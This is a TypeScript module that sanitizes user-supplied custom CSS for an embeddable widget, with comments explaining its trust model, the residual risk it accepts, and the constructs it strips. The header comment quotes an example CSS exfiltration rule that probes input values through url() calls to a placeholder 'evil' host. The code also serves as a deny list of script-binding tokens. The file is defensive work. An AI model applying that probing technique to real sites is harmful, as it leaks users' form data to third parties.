/**
 * Defense-in-depth sanitizer for collaborator-supplied custom CSS (WP-15
 * hardening). Applied server-side in `data.ts` before the payload is served,
 * so the embed loader itself stays tiny and dependency-free.
 *
 * TRUST MODEL — this is NOT a security boundary. Custom CSS is a
 * trusted-collaborator feature: anyone with editor access to a widget can
 * already control its public content, and CSS fundamentally controls the
 * visual rendering of whatever it applies to. Regex-based CSS sanitization
 * cannot be complete (obfuscation via escapes, whitespace, comments,
 * malformed-but-recoverable constructs). What this module does is remove the
 * highest-risk, lowest-legitimate-value constructs:
 *
 *   - `@import` — loads attacker-controlled external stylesheets.
 *   - external/protocol `url(...)` — loads external resources and enables
 *     data-exfiltration side channels (e.g. attribute-value probing via
 *     `input[value^=x] { background: url(//evil/x) }`). Fragment refs (`#x`)
 *     and `data:image/...` URIs are preserved for legitimate theming.
 *   - legacy script-execution vectors: `expression()`, `javascript:`,
 *     `vbscript:`, `-moz-binding`, `behavior:` (dead in modern browsers but
 *     trivial to strip).
 *   - comments (used to obfuscate the tokens above) and over-long input.
 *
 * RESIDUAL RISK (documented, accepted): a malicious editor can still deface
 * or overlay the host page visually (position:fixed overlays, hiding content,
 * restyling host elements). They cannot execute script or load external
 * resources through the constructs above, but visual defacement remains
 * possible by design. Widget owners must treat editor access as delegating
 * control over their site's appearance. A full fix requires sandboxed
 * rendering (iframe) — rejected for Phase 1 as a disproportionate architecture
 * change for a trusted-collaborator feature. See architecture.md.
 */

/** Maximum custom CSS length served to browsers; longer input is truncated. */
export const CUSTOM_CSS_MAX_LENGTH = 8_000;

/**
 * Sanitizes collaborator-supplied custom CSS. Pure and deterministic.
 *
 * @param css - Raw custom CSS from widget config (`null`/empty pass through as `null`).
 * @returns Sanitized CSS, or `null` when there is nothing to serve.
 */
export function sanitizeCustomCss(css: string | null | undefined): string | null {
  if (css === null || css === undefined) return null;
  let out = css.trim();
  if (out.length === 0) return null;

  // Cap length first so the regexes below never run on unbounded input.
  if (out.length > CUSTOM_CSS_MAX_LENGTH) {
    out = out.slice(0, CUSTOM_CSS_MAX_LENGTH);
  }

  // Strip comments — they exist in CSS almost exclusively to obfuscate the
  // token matching below (e.g. `expre/*x*/ssion`) or annotate source, and are
  // never needed at runtime.
  out = out.replace(/\/\*[\s\S]*?\*\//g, '');

  // Strip @import statements entirely (up to their terminating semicolon).
  out = out.replace(/@import\b[^;]*(?:;|$)/gi, '');

  // Neutralize external url(...) references. Keep fragment refs (#id) and
  // data:image/ URIs; replace anything else with `none`.
  out = out.replace(
    /url\(\s*(?:"([^"]*)"|'([^']*)'|([^)"'\s][^)]*?))?\s*\)/gi,
    (match, dq, sq, bare) => {
      const raw = (dq ?? sq ?? bare ?? '').trim().toLowerCase();
      if (raw.startsWith('#') || raw.startsWith('data:image/')) return match;
      return 'none';
    },
  );

  // Neutralize legacy script-binding vectors. Replacements must not contain
  // the original tokens, or the strip would be a no-op.
  out = out.replace(/expression\s*\(/gi, 'void(');
  out = out.replace(/javascript\s*:/gi, 'x-removed:');
  out = out.replace(/vbscript\s*:/gi, 'x-removed:');
  out = out.replace(/-moz-binding/gi, 'x-removed-binding');
  out = out.replace(/behavior\s*:/gi, 'x-removed:');

  const result = out.trim();
  return result.length === 0 ? null : result;
}
